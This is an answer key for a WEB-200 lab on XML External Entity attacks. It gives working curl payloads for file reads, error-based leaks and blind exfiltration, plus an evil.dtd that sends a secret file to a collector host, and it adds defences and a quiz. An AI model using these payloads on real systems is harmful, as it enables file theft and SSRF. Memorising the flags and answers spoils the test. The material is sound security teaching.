# Answers: XML External Entities

Course: WEB-200 (Web Attacks with Kali Linux) · Module 08 · Level 200 (OSWA)

Full worked solutions for `lab/README.md`, against the local containers (`app` on
`http://localhost:8080`, `oob` on `http://localhost:8000`). Payloads that the **app** fetches use
the compose service name `http://oob:8000/...`; you read the listener from the host. A self-check
quiz is at the end.

Planted flag values baked into the target image (verify against your own output):

```
local.txt  WEB200-XXE-INBAND-7c1f9a2b   (Exercise 2)
error.txt  WEB200-XXE-ERROR-a9b4e60d    (Exercise 3)
oob.txt    WEB200-XXE-OOB-3e5d81f4      (Exercise 4)
```

Solution DTDs ship beside this file: `err.dtd` (Exercise 3) and `evil.dtd` (Exercise 4). Copy the
relevant one into `lab/listener/www/` before triggering it.

> Reminder: every command here targets only the lab containers on `127.0.0.1`.

---

## Exercise 1 — Discovery: prove entity expansion (FLAG 1)

Send an internal entity and reference it in `<name>`:

```bash
curl -s -X POST http://localhost:8080/api/import -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?>
<!DOCTYPE catalog [ <!ENTITY probe "ENTITY-EXPANSION-WORKS"> ]>
<catalog><product><name>&probe;</name></product></catalog>'
```

Output:

```
Imported product: ENTITY-EXPANSION-WORKS
```

**FLAG 1** = the app echoing your internal entity's value. The parser expanded `&probe;`, so entity
processing is on.

**Why this is not yet proof of external entities.** An **internal** entity is just a literal string
macro — expanding it needs no file access or network. A parser can expand internal entities while
still refusing `SYSTEM` (external) ones. The next test is a single *external* entity pointing at a
file you can predict (Exercise 2); if that comes back, external resolution is enabled too.

---

## Exercise 2 — Classic in-band file read (FLAG 2)

Sanity-check the primitive on a world-readable file first:

```bash
curl -s -X POST http://localhost:8080/api/import -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?>
<!DOCTYPE catalog [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<catalog><product><name>&xxe;</name></product></catalog>' | head -3
```

```
Imported product: root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```

Now read the planted secret:

```bash
curl -s -X POST http://localhost:8080/api/import -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?>
<!DOCTYPE catalog [ <!ENTITY xxe SYSTEM "file:///opt/app/secret/local.txt"> ]>
<catalog><product><name>&xxe;</name></product></catalog>'
```

```
Imported product: WEB200-XXE-INBAND-7c1f9a2b
```

**FLAG 2 = `WEB200-XXE-INBAND-7c1f9a2b`.**

**Why it works.** The parser is built with `resolve_entities=True`, `load_dtd=True`,
`no_network=False` (see `app/app.py`). It therefore loads the internal DTD, resolves the external
`SYSTEM` entity by opening the file, and substitutes the bytes into `<name>`; the app reflects
`<name>` back. This is the directory-traversal file-read outcome from Module 07, delivered via an XML
entity instead of a `../` path.

**Dead end worth knowing.** A direct `file://` read of a file containing `<`, `&`, or `]]>` breaks
the parse. For such files, base64 the content with `php://filter` (PHP targets) or wrap it in CDATA
via parameter entities. The lab's single-line secrets do not need this.

---

## Exercise 3 — Error-based extraction (FLAG 3)

The target (`error.txt`) is not reflected directly — you force it into an error message. Use the
shipped `err.dtd`:

```dtd
<!ENTITY % file SYSTEM "file:///opt/app/secret/error.txt">
<!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%err;
```

Host it:

```bash
cp answers/err.dtd lab/listener/www/err.dtd
```

Trigger from `/api/import`:

```bash
curl -s -X POST http://localhost:8080/api/import -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?>
<!DOCTYPE catalog [ <!ENTITY % remote SYSTEM "http://oob:8000/err.dtd"> %remote; ]>
<catalog><product><name>x</name></product></catalog>'
```

```
Import warning: failed to load external entity "file:///nonexistent/WEB200-XXE-ERROR-a9b4e60d"
Imported product: x
```

**FLAG 3 = `WEB200-XXE-ERROR-a9b4e60d`** — read out of the `file:///nonexistent/...` path in the
warning.

**The mechanics.**
- `%file` captures `error.txt`.
- `%eval`'s value is itself a declaration: `<!ENTITY % err SYSTEM 'file:///nonexistent/%file;'>`. The
  `&#x25;` is the numeric character reference for `%` — a literal `%` is illegal at that position
  inside a markup declaration, so you encode it and let expansion turn it back into `%`.
- Expanding `%eval` defines `%err`; expanding `%err` makes the parser try to open
  `file:///nonexistent/<contents-of-error.txt>`, which does not exist, so libxml2 emits
  `failed to load external entity "..."` — and the "..." is the file's contents.

**Why the external DTD.** libxml2 forbids a parameter-entity reference *within* a markup declaration
in the **internal** subset (you would get `PEReferences forbidden in internal subset`). Moving the
`%eval`/`%err` construction into an external DTD removes that restriction. The in-band document only
needs `%remote;` to pull the DTD in.

**Note on libxml2.** The failed load is a *warning*, not a fatal exception; the app surfaces its
`parser.error_log` as `Import warning:` lines (verbose apps and PHP's `libxml_get_errors()` do the
same). If a target raises it as a hard error instead, you would read it from the error body.

---

## Exercise 4 — Blind out-of-band exfiltration (FLAG 4)

`/api/subscribe` reflects nothing and swallows errors — exfiltrate over the network. Use the shipped
`evil.dtd`:

```dtd
<!ENTITY % file SYSTEM "file:///opt/app/secret/oob.txt">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://oob:8000/collect?x=%file;'>">
%eval;
%exfil;
```

Host it and make sure your listener log is open:

```bash
cp answers/evil.dtd lab/listener/www/evil.dtd
docker compose logs -f oob          # in a second terminal
```

Trigger from the blind endpoint:

```bash
curl -s -X POST http://localhost:8080/api/subscribe -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?>
<!DOCTYPE data [ <!ENTITY % remote SYSTEM "http://oob:8000/evil.dtd"> %remote; ]>
<data>hi</data>'
```

Response is just `Subscription received`. The listener log shows:

```
[...] GET  /evil.dtd
[...] GET  /collect?x=WEB200-XXE-OOB-3e5d81f4
           decoded: /collect?x=WEB200-XXE-OOB-3e5d81f4
```

**FLAG 4 = `WEB200-XXE-OOB-3e5d81f4`** — the value in the `x=` parameter the app sent to your
listener.

**Why in-band / error-based can't solve it.** `/api/subscribe` returns a constant string and catches
`XMLSyntaxError` silently, so there is no reflection and no error channel. The parse still *runs*,
though — including the external-DTD fetch and `%exfil` request — so the only observable side effect
is the outbound HTTP call. That is the blind OOB channel.

**Why `oob:8000` and not `localhost`.** The request is made by the **app container**. Inside that
container `localhost` is the app itself; the listener is reachable by its compose service name
`oob`. Getting this wrong produces a connection error (or a request looping back to the app) and no
callback.

---

## Exercise 5 — XXE as SSRF, then lock it down (TASK A + TASK B)

### TASK A — SSRF

Point an external general entity at an `http://` URL on your listener:

```bash
curl -s -X POST http://localhost:8080/api/import -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?>
<!DOCTYPE catalog [ <!ENTITY ssrf SYSTEM "http://oob:8000/ssrf-probe-8f3a"> ]>
<catalog><product><name>&ssrf;</name></product></catalog>'
```

```
Imported product: ok
```

and the listener log shows:

```
[...] GET  /ssrf-probe-8f3a
```

**SSRF proven.** Here it was **in-band**: the body the app fetched (`ok`, served by the listener) was
reflected into `<name>`, *and* the request hit the log. Against a real internal service the reflected
body is the loot; against one that returns non-XML or errors, you fall back to the log-only (blind)
signal. This is Module 10's SSRF reached through an XML parser — the same reason egress filtering
appears in both modules' mitigations.

### TASK B — defence

The whole lab rests on three parser flags in `app/app.py`'s `vuln_parser()`:

```python
etree.XMLParser(resolve_entities=True, load_dtd=True, no_network=False, ...)
```

| Flag (vulnerable value) | What it enables | Safe value |
|---|---|---|
| `resolve_entities=True` | Expands general/parameter entities (the whole attack) | `resolve_entities=False` |
| `load_dtd=True` | Loads the DOCTYPE/DTD, incl. external DTDs (Ex 3 & 4) | `load_dtd=False` |
| `no_network=False` | Lets `SYSTEM` URIs use `http(s)://` (SSRF + OOB) | `no_network=True` |

**Single best change:** replace the hand-rolled parser with **`defusedxml`**:

```python
from defusedxml.lxml import fromstring   # instead of lxml.etree.fromstring + a tuned parser
```

`defusedxml` rejects DTDs/external entities by default. Equivalently, set
`resolve_entities=False, load_dtd=False, no_network=True`. After rebuilding
(`docker compose up -d --build`), re-running Exercises 2–5 yields:

- Ex 2/3: `&xxe;` / the external DTD no longer resolve — no file contents, no warning leak.
- Ex 4: no outbound DTD fetch — the listener stays silent.
- Ex 5: the `http://` entity is not fetched — no SSRF.

One change neutralises every flag, which is exactly why "disable DTD/external-entity processing" is
the authoritative XXE fix. Egress filtering (blocking the app's outbound access to `oob`/internal
ranges) is defence in depth: it kills Ex 4 and the blind half of Ex 5 but not the local file read.

---

## Self-check quiz

1. What single XML construct must appear in a document for an entity-based XXE to be possible, and
   what is the fallback technique when you cannot add it (e.g. inside a SOAP envelope)?
2. Distinguish an **internal** entity from an **external** entity, and a **general** entity (`&x;`)
   from a **parameter** entity (`%x;`). Which pair is essential for *blind* XXE, and why?
3. You send `<!ENTITY probe "HELLO">` + `&probe;` and it echoes `HELLO`, but `<!ENTITY xxe SYSTEM
   "file:///etc/passwd">` + `&xxe;` returns nothing. What does this tell you about the parser, and
   what do you try next?
4. Why does blind XXE almost always require an **external** DTD hosted on a server you control,
   rather than a self-contained payload in the document's internal subset?
5. In the error-based DTD, what is `&#x25;` and why is it necessary?
6. An endpoint parses XML, reflects nothing, and returns no errors, and your egress to the internet
   is blocked. Rank your remaining options and name the one control that has defeated you.
7. Your OOB payload targets `http://localhost:8000/...` and nothing arrives at your listener, even
   though the app clearly parsed the XML. What is the most likely cause in a containerised lab?
8. Give the one parser-level change that defeats in-band, error-based, blind-OOB, *and* SSRF XXE at
   once, and name the Python library that applies it by default.
9. Egress filtering is listed as an XXE mitigation. Which XXE variants does it stop, and which does
   it **not**, and why?
10. Name three log/WAF signatures that indicate an XXE attempt, and explain why signatures alone are
    not a sufficient fix.

### Answers

1. A **`DOCTYPE`** (which carries the DTD where entities are declared). Without it there is no DTD and
   no entity declarations. Fallback: **XInclude** (`<xi:include parse="text" href="file:///..."/>`),
   which needs no `DOCTYPE` and works when the server wraps your input in its own envelope — provided
   XInclude processing is enabled.
2. **Internal** = literal value (`<!ENTITY x "abc">`); **external** = a `SYSTEM`/`PUBLIC` URI the
   parser dereferences (`<!ENTITY x SYSTEM "file:///...">`). **General** entities are referenced in
   the body with `&x;`; **parameter** entities are referenced inside the DTD with `%x;`. Blind XXE
   needs **parameter entities** (in an external DTD): they let you build and trigger a second entity
   dynamically on the server side, which is how you smuggle data out with no reflection.
3. The parser expands entities but has **external entity resolution disabled** (internal works,
   `SYSTEM` does not) — or network/DTD loading off. Next: confirm with another local `file://` read,
   then try **error-based** (force the content into a parse error) and, failing that, **blind OOB**
   via an external DTD.
4. Because a parameter-entity reference *inside a markup declaration* is forbidden in the **internal**
   subset (`PEReferences forbidden in internal subset`). The nested-entity construction that builds
   the exfiltration entity is only legal in an **external** DTD, so the document just references the
   hosted DTD (`%remote;`) and the real logic lives there.
5. `&#x25;` is the numeric character reference for the `%` character. A literal `%` is not permitted
   at that position inside a markup declaration, so you write `&#x25;`; when the entity value is
   expanded it becomes `%`, forming the nested parameter-entity declaration.
6. Options, best to worst: in-band reflection (gone), error-based (gone — no errors), blind OOB (gone
   — no egress). With no reflection, no errors, and no outbound reachability you are effectively out
   of channels; the control that defeated you is **egress filtering / network isolation** of the app
   server (plus suppressed errors). This is why blind XXE depends on the server reaching your
   listener.
7. From **inside the app container**, `localhost` is the app itself, not your listener. The `SYSTEM`
   URL must use the address the *app* can reach — the compose **service name** (`http://oob:8000/`).
   `localhost` either errors or loops back to the app, so no callback lands.
8. Disable DTD/external-entity processing — concretely `resolve_entities=False, load_dtd=False,
   no_network=True` (or, stronger, reject any `DOCTYPE` with `disallow-doctype-decl`). The Python
   library that does this by default is **`defusedxml`**.
9. Egress filtering stops the variants that require an **outbound connection**: blind **OOB
   exfiltration** and **XXE-SSRF to external hosts**. It does **not** stop **in-band local file read**
   or **error-based** extraction, because those never leave the server — the data comes back in the
   HTTP response the attacker already has. Hence it is defence in depth, not the fix.
10. Any three of: XML bodies containing `<!DOCTYPE`, `<!ENTITY`, `SYSTEM`, `PUBLIC`, `<xi:include`, or
    `file://`/`php://`/`expect://`/`gopher://` schemes; parser logs showing `failed to load external
    entity` or `PEReferences forbidden`; and an app server making unexpected outbound requests
    (especially to `169.254.169.254` or internal ranges) correlated with an XML request. Signatures
    are evadable (UTF-16/encoding tricks, whitespace, parameter-entity indirection, uploads), so they
    are a tripwire; the authoritative fix remains disabling DTD/external-entity processing.
